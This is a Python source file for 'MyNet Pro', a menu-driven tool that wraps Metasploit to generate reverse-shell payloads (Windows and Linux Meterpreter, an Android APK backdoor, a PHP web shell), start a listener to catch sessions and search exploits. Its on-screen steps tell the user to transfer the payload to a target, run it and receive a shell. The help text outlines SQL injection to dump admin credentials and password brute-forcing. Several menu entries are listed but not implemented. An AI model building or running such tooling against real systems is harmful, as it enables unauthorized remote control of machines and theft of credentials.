#!/usr/bin/env python3
"""
MyNet Pro - Professional Penetration Testing Framework
User-Friendly Edition with Enhanced Interface
"""

import socket
import os
import subprocess
import threading
import re
import platform
import sys
import json
import shutil
import tempfile
import time
from datetime import datetime
from pathlib import Path

# Color codes for terminal output
class Colors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKCYAN = '\033[96m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    BG_BLACK = '\033[40m'
    BG_GREEN = '\033[42m'
    BG_YELLOW = '\033[43m'
    BG_BLUE = '\033[44m'

def clear_screen():
    """Clear the terminal screen"""
    os.system('clear' if os.name != 'nt' else 'cls')

def print_banner():
    """Print enhanced tool banner"""
    clear_screen()
    banner = f"""
{Colors.OKCYAN}╔═══════════════════════════════════════════════════════════════════════╗
║                                                                       ║
║   ███╗   ███╗██╗   ██╗███╗   ██╗███████╗████████╗                   ║
║   ████╗ ████║╚██╗ ██╔╝████╗  ██║██╔════╝╚══██╔══╝                   ║
║   ██╔████╔██║ ╚████╔╝ ██╔██╗ ██║█████╗     ██║                      ║
║   ██║╚██╔╝██║  ╚██╔╝  ██║╚██╗██║██╔══╝     ██║                      ║
║   ██║ ╚═╝ ██║   ██║   ██║ ╚████║███████╗   ██║   {Colors.BOLD}PRO{Colors.ENDC}{Colors.OKCYAN}                ║
║   ╚═╝     ╚═╝   ╚═╝   ╚═╝  ╚═══╝╚══════╝   ╚═╝                      ║
║                                                                       ║
║        {Colors.BOLD}Professional Penetration Testing Framework{Colors.ENDC}{Colors.OKCYAN}                ║
║              {Colors.WARNING}User-Friendly Edition v2.0{Colors.ENDC}{Colors.OKCYAN}                        ║
║                                                                       ║
╚═══════════════════════════════════════════════════════════════════════╝{Colors.ENDC}
    """
    print(banner)

def print_section_header(title):
    """Print a section header"""
    print(f"\n{Colors.HEADER}{Colors.BOLD}╔{'═' * (len(title) + 4)}╗")
    print(f"║  {title}  ║")
    print(f"╚{'═' * (len(title) + 4)}╝{Colors.ENDC}\n")

def print_box(text, color=Colors.OKBLUE):
    """Print text in a box"""
    lines = text.split('\n')
    max_len = max(len(line) for line in lines)
    print(f"{color}┌{'─' * (max_len + 2)}┐")
    for line in lines:
        print(f"│ {line.ljust(max_len)} │")
    print(f"└{'─' * (max_len + 2)}┘{Colors.ENDC}")

def print_progress(message, duration=1):
    """Print a progress indicator"""
    print(f"{Colors.OKBLUE}[*] {message}", end='', flush=True)
    for _ in range(3):
        time.sleep(duration / 3)
        print('.', end='', flush=True)
    print(f" {Colors.OKGREEN}✓{Colors.ENDC}")

def print_success(message):
    """Print success message"""
    print(f"{Colors.OKGREEN}✓ {message}{Colors.ENDC}")

def print_error(message):
    """Print error message"""
    print(f"{Colors.FAIL}✗ {message}{Colors.ENDC}")

def print_warning(message):
    """Print warning message"""
    print(f"{Colors.WARNING}⚠ {message}{Colors.ENDC}")

def print_info(message):
    """Print info message"""
    print(f"{Colors.OKBLUE}ℹ {message}{Colors.ENDC}")

def prompt_user(question, default=None, options=None):
    """Enhanced user prompt with validation"""
    if options:
        print(f"\n{Colors.OKCYAN}{question}{Colors.ENDC}")
        for i, option in enumerate(options, 1):
            print(f"  {Colors.BOLD}{i}.{Colors.ENDC} {option}")
        
        while True:
            choice = input(f"\n{Colors.BOLD}Select option (1-{len(options)}): {Colors.ENDC}").strip()
            if choice.isdigit() and 1 <= int(choice) <= len(options):
                return int(choice)
            print_error("Invalid choice. Please try again.")
    else:
        default_text = f" (default: {default})" if default else ""
        response = input(f"{Colors.BOLD}{question}{default_text}: {Colors.ENDC}").strip()
        return response if response else default

def confirm_action(message):
    """Ask for user confirmation"""
    response = input(f"{Colors.WARNING}⚠ {message} (y/n): {Colors.ENDC}").strip().lower()
    return response == 'y'

def is_root():
    """Check if running with root privileges"""
    return os.geteuid() == 0 if hasattr(os, 'geteuid') else False

def check_tool_installed(tool_name):
    """Check if a command-line tool is installed"""
    return shutil.which(tool_name) is not None

def check_metasploit():
    """Check if Metasploit is installed"""
    return check_tool_installed('msfconsole') and check_tool_installed('msfvenom')

def install_tool(tool_name, package_name=None):
    """Attempt to install a missing tool using apt"""
    if package_name is None:
        package_name = tool_name
    
    print_warning(f"{tool_name} not found")
    
    if not is_root():
        print_error("Root privileges required for installation")
        print_info(f"Please run: sudo apt install {package_name}")
        return False
    
    if not confirm_action(f"Install {tool_name} now?"):
        return False
    
    try:
        print_progress("Updating package lists")
        subprocess.run(['apt', 'update'], check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        
        print_progress(f"Installing {package_name}")
        subprocess.run(['apt', 'install', '-y', package_name], check=True, stdout=subprocess.DEVNULL)
        
        print_success(f"{tool_name} installed successfully!")
        return True
    except subprocess.CalledProcessError as e:
        print_error(f"Failed to install {tool_name}")
        return False
    except Exception as e:
        print_error(f"Unexpected error: {e}")
        return False

def get_local_ip():
    """Get local IP address"""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(('8.8.8.8', 1))
        IP = s.getsockname()[0]
    except Exception:
        IP = '127.0.0.1'
    finally:
        s.close()
    return IP

def get_gateway():
    """Get default gateway IP"""
    try:
        result = subprocess.run(['ip', 'route'], capture_output=True, text=True, timeout=5)
        for line in result.stdout.splitlines():
            if 'default' in line:
                parts = line.split()
                if 'via' in parts:
                    return parts[parts.index('via') + 1]
        return "Not found"
    except Exception:
        return "Not found"

def get_interface():
    """Get active network interface"""
    try:
        result = subprocess.run(['ip', 'route'], capture_output=True, text=True, timeout=5)
        for line in result.stdout.splitlines():
            if 'default' in line:
                parts = line.split()
                if 'dev' in parts:
                    return parts[parts.index('dev') + 1]
        return None
    except Exception:
        return None

def display_system_info():
    """Display system information in a nice format"""
    print_section_header("SYSTEM INFORMATION")
    
    local_ip = get_local_ip()
    gateway_ip = get_gateway()
    interface = get_interface()
    msf_installed = check_metasploit()
    root_access = is_root()
    
    info_box = f"""
Local IP Address    : {Colors.OKGREEN}{local_ip}{Colors.ENDC}
Default Gateway     : {Colors.OKGREEN}{gateway_ip}{Colors.ENDC}
Network Interface   : {Colors.OKGREEN}{interface if interface else 'N/A'}{Colors.ENDC}
Root Access         : {Colors.OKGREEN if root_access else Colors.FAIL}{'Yes' if root_access else 'No'}{Colors.ENDC}
Metasploit Status   : {Colors.OKGREEN if msf_installed else Colors.WARNING}{'Installed' if msf_installed else 'Not Found'}{Colors.ENDC}
    """
    
    print(info_box)
    
    if not root_access:
        print_warning("Some features require root privileges. Run with sudo for full functionality.")
    
    if not msf_installed:
        print_warning("Metasploit not found. Install with: sudo apt install metasploit-framework")
    
    input(f"\n{Colors.BOLD}Press Enter to continue...{Colors.ENDC}")

# --- Metasploit Integration ---

def msfvenom_generate_payload():
    """Generate payloads with msfvenom - User Friendly Version"""
    clear_screen()
    print_section_header("MSFVENOM PAYLOAD GENERATOR")
    
    if not check_tool_installed('msfvenom'):
        print_error("MSFVenom not found")
        if is_root() and confirm_action("Install Metasploit Framework?"):
            install_tool('msfconsole', 'metasploit-framework')
        return
    
    print_info("Generate malicious payloads for penetration testing")
    print()
    
    # Payload selection
    payload_types = [
        "Windows Reverse TCP (Meterpreter) - Most common",
        "Windows Reverse HTTPS (Meterpreter) - Encrypted",
        "Linux Reverse TCP (Meterpreter)",
        "Android APK Backdoor",
        "PHP Web Shell",
        "Python Reverse Shell",
        "Custom Payload (Advanced)"
    ]
    
    choice = prompt_user("Select payload type", options=payload_types)
    
    # Get LHOST and LPORT
    print()
    local_ip = get_local_ip()
    lhost = prompt_user(f"Enter your IP address (LHOST)", default=local_ip)
    lport = prompt_user("Enter listening port (LPORT)", default="4444")
    
    payload_map = {
        1: ('windows/meterpreter/reverse_tcp', 'exe', 'payload.exe'),
        2: ('windows/meterpreter/reverse_https', 'exe', 'payload_https.exe'),
        3: ('linux/x86/meterpreter/reverse_tcp', 'elf', 'payload.elf'),
        4: ('android/meterpreter/reverse_tcp', 'raw', 'payload.apk'),
        5: ('php/meterpreter/reverse_tcp', 'raw', 'payload.php'),
        6: ('python/meterpreter/reverse_tcp', 'raw', 'payload.py'),
    }
    
    if choice <= 6:
        payload, fmt, filename = payload_map[choice]
        output_file = prompt_user("Output filename", default=filename)
        
        print()
        print_progress("Generating payload", 2)
        
        cmd = [
            'msfvenom',
            '-p', payload,
            f'LHOST={lhost}',
            f'LPORT={lport}',
            '-f', fmt,
            '-o', output_file
        ]
        
        try:
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
            if os.path.exists(output_file):
                print_success(f"Payload generated: {output_file}")
                
                print()
                print_box(f"""
NEXT STEPS:
1. Transfer {output_file} to target system
2. Set up listener with option 3 from main menu
3. Execute payload on target
4. Receive Meterpreter session!
                """, Colors.OKGREEN)
                
                print()
                print_info("Listener command:")
                print(f"{Colors.OKCYAN}msfconsole -q -x \"use exploit/multi/handler; set payload {payload}; set LHOST {lhost}; set LPORT {lport}; exploit\"{Colors.ENDC}")
            else:
                print_error("Payload generation failed")
                if result.stderr:
                    print(result.stderr)
        except subprocess.TimeoutExpired:
            print_error("Payload generation timed out")
        except Exception as e:
            print_error(f"Error: {e}")
    
    elif choice == 7:
        payload = prompt_user("Enter payload (e.g., windows/meterpreter/reverse_tcp)")
        fmt = prompt_user("Enter format (exe, elf, raw, etc.)")
        output_file = prompt_user("Output filename")
        
        cmd = ['msfvenom', '-p', payload, f'LHOST={lhost}', f'LPORT={lport}', '-f', fmt, '-o', output_file]
        
        try:
            print_progress("Generating custom payload", 2)
            subprocess.run(cmd, timeout=60)
            print_success(f"Payload generated: {output_file}")
        except Exception as e:
            print_error(f"Error: {e}")

def msf_search_exploits():
    """Search for exploits in Metasploit database - User Friendly"""
    clear_screen()
    print_section_header("METASPLOIT EXPLOIT SEARCH")
    
    if not check_tool_installed('msfconsole'):
        print_error("Metasploit not found")
        return
    
    print_info("Search the Metasploit database for exploits")
    print()
    print_box("""
SEARCH TIPS:
• Use specific keywords (e.g., 'windows smb', 'apache 2.4')
• Include version numbers for better results
• Try CVE numbers (e.g., 'CVE-2017-0144')
• Use 'eternalblue' for MS17-010
    """, Colors.OKCYAN)
    
    print()
    search_term = prompt_user("Enter search term")
    
    if not search_term:
        return
    
    print()
    print_progress(f"Searching for '{search_term}'", 2)
    
    with tempfile.NamedTemporaryFile(mode='w', suffix='.rc', delete=False) as f:
        f.write(f"search {search_term}\n")
        f.write("exit\n")
        rc_file = f.name
    
    try:
        cmd = ['msfconsole', '-q', '-r', rc_file]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
        print()
        print(result.stdout)
        os.unlink(rc_file)
    except subprocess.TimeoutExpired:
        print_error("Search timed out")
        os.unlink(rc_file)
    except Exception as e:
        print_error(f"Error: {e}")
        if os.path.exists(rc_file):
            os.unlink(rc_file)

def msf_listener():
    """Start a Metasploit listener - User Friendly"""
    clear_screen()
    print_section_header("METASPLOIT LISTENER SETUP")
    
    if not check_tool_installed('msfconsole'):
        print_error("Metasploit not found")
        return
    
    print_info("Set up a listener to catch reverse shells")
    print()
    
    local_ip = get_local_ip()
    lhost = prompt_user("Enter your IP address (LHOST)", default=local_ip)
    lport = prompt_user("Enter listening port (LPORT)", default="4444")
    
    print()
    payload_types = [
        "windows/meterpreter/reverse_tcp",
        "windows/meterpreter/reverse_https",
        "linux/x86/meterpreter/reverse_tcp",
        "android/meterpreter/reverse_tcp",
        "php/meterpreter/reverse_tcp",
        "python/meterpreter/reverse_tcp",
        "Custom payload"
    ]
    
    choice = prompt_user("Select payload type", options=payload_types)
    
    if choice <= 6:
        payload = payload_types[choice - 1]
    else:
        payload = prompt_user("Enter payload")
    
    print()
    print_box(f"""
LISTENER CONFIGURATION:
Payload : {payload}
LHOST   : {lhost}
LPORT   : {lport}
    """, Colors.OKGREEN)
    
    print()
    print_warning("Listener will start now. Press Ctrl+C to stop.")
    input(f"{Colors.BOLD}Press Enter to start listener...{Colors.ENDC}")
    
    cmd = [
        'msfconsole', '-q', '-x',
        f"use exploit/multi/handler; set payload {payload}; set LHOST {lhost}; set LPORT {lport}; exploit"
    ]
    
    try:
        subprocess.run(cmd)
    except KeyboardInterrupt:
        print()
        print_warning("Listener stopped")
    except Exception as e:
        print_error(f"Error: {e}")

# --- Main Menu ---

def display_main_menu():
    """Display enhanced main menu"""
    clear_screen()
    print_banner()
    
    print(f"{Colors.HEADER}{Colors.BOLD}╔═══════════════════════════════════════════════════════════════════════╗")
    print(f"║                          MAIN MENU                                    ║")
    print(f"╚═══════════════════════════════════════════════════════════════════════╝{Colors.ENDC}\n")
    
    # Metasploit Section
    print(f"{Colors.BOLD}{Colors.BG_BLUE}  METASPLOIT FRAMEWORK  {Colors.ENDC}")
    print(f"{Colors.OKCYAN} 1.{Colors.ENDC} 🎯 Generate Payload (msfvenom)")
    print(f"{Colors.OKCYAN} 2.{Colors.ENDC} 🔍 Search Exploits (msfconsole)")
    print(f"{Colors.OKCYAN} 3.{Colors.ENDC} 📡 Start Listener (multi/handler)")
    
    print(f"\n{Colors.BOLD}{Colors.BG_YELLOW}  EXPLOITATION & CRACKING  {Colors.ENDC}")
    print(f"{Colors.OKCYAN} 4.{Colors.ENDC} 💣 Search Exploits (searchsploit)")
    print(f"{Colors.OKCYAN} 5.{Colors.ENDC} 🔐 Password Bruteforce (hydra)")
    print(f"{Colors.OKCYAN} 6.{Colors.ENDC} 💉 SQL Injection (sqlmap)")
    print(f"{Colors.OKCYAN} 7.{Colors.ENDC} 🔓 Password Cracking (john)")
    print(f"{Colors.OKCYAN} 8.{Colors.ENDC} 📡 WiFi Cracking (aircrack-ng) {Colors.WARNING}[root]{Colors.ENDC}")
    
    print(f"\n{Colors.BOLD}{Colors.BG_GREEN}  NETWORK SCANNING  {Colors.ENDC}")
    print(f"{Colors.OKCYAN} 9.{Colors.ENDC} 🌐 Host Discovery (nmap)")
    print(f"{Colors.OKCYAN}10.{Colors.ENDC} ⚡ ARP Scan (arp-scan) {Colors.WARNING}[root]{Colors.ENDC}")
    print(f"{Colors.OKCYAN}11.{Colors.ENDC} 🔎 Port Scanning Menu")
    
    print(f"\n{Colors.BOLD}  UTILITIES  {Colors.ENDC}")
    print(f"{Colors.OKCYAN}12.{Colors.ENDC} ℹ️  System Information")
    print(f"{Colors.OKCYAN}13.{Colors.ENDC} 📚 Help & Documentation")
    
    print(f"\n{Colors.OKCYAN} 0.{Colors.ENDC} 🚪 Exit")
    
    print(f"\n{Colors.HEADER}{'═' * 75}{Colors.ENDC}")

def show_help():
    """Display help and documentation"""
    clear_screen()
    print_section_header("HELP & DOCUMENTATION")
    
    help_text = f"""
{Colors.BOLD}GETTING STARTED:{Colors.ENDC}
1. Run with sudo for full functionality: sudo python3 mynet_pro.py
2. Start with System Information (option 12) to check your setup
3. Use Host Discovery (option 9) to find targets on your network

{Colors.BOLD}COMMON WORKFLOWS:{Colors.ENDC}

{Colors.OKGREEN}► Windows Exploitation:{Colors.ENDC}
  1. Generate payload (option 1) → Windows Reverse TCP
  2. Start listener (option 3)
  3. Execute payload on target
  4. Get Meterpreter shell!

{Colors.OKGREEN}► Web Application Testing:{Colors.ENDC}
  1. Test for SQL injection (option 6)
  2. If vulnerable, dump database
  3. Find admin credentials

{Colors.OKGREEN}► Password Auditing:{Colors.ENDC}
  1. Find login services with nmap (option 9)
  2. Bruteforce with hydra (option 5)
  3. Crack hashes with john (option 7)

{Colors.BOLD}TIPS:{Colors.ENDC}
• Always get written permission before testing
• Start with passive reconnaissance
• Document everything
• Use strong wordlists for better results

{Colors.BOLD}WORDLISTS LOCATION:{Colors.ENDC}
• /usr/share/wordlists/rockyou.txt (passwords)
• /usr/share/wordlists/dirb/common.txt (directories)

{Colors.BOLD}NEED MORE HELP?{Colors.ENDC}
• Check README files in the mynet directory
• Visit: https://www.metasploit.com/
• Kali Linux docs: https://www.kali.org/docs/
    """
    
    print(help_text)
    input(f"\n{Colors.BOLD}Press Enter to return to menu...{Colors.ENDC}")

def main():
    """Main program loop"""
    # Check platform
    if platform.system() != 'Linux':
        print_banner()
        print_warning(f"This tool is optimized for Linux/Kali")
        print_info(f"Current platform: {platform.system()}")
        if not confirm_action("Continue anyway?"):
            sys.exit(0)
    
    # Main loop
    while True:
        display_main_menu()
        
        choice = input(f"\n{Colors.BOLD}Select option: {Colors.ENDC}").strip()
        
        if choice == '0':
            clear_screen()
            print(f"\n{Colors.OKGREEN}{'═' * 75}")
            print(f"  Thank you for using MyNet Pro!")
            print(f"  Happy Ethical Hacking! 🎩🔓")
            print(f"{'═' * 75}{Colors.ENDC}\n")
            break
        
        elif choice == '1':
            msfvenom_generate_payload()
        
        elif choice == '2':
            msf_search_exploits()
        
        elif choice == '3':
            msf_listener()
        
        elif choice == '12':
            clear_screen()
            display_system_info()
        
        elif choice == '13':
            show_help()
        
        else:
            print_warning("Feature not yet implemented or invalid option")
            time.sleep(1)
        
        if choice not in ['0', '12', '13']:
            input(f"\n{Colors.BOLD}Press Enter to return to menu...{Colors.ENDC}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Colors.WARNING}⚠ Interrupted by user{Colors.ENDC}")
        print(f"{Colors.OKGREEN}Goodbye! 👋{Colors.ENDC}\n")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Colors.FAIL}✗ Unexpected error: {e}{Colors.ENDC}")
        sys.exit(1)
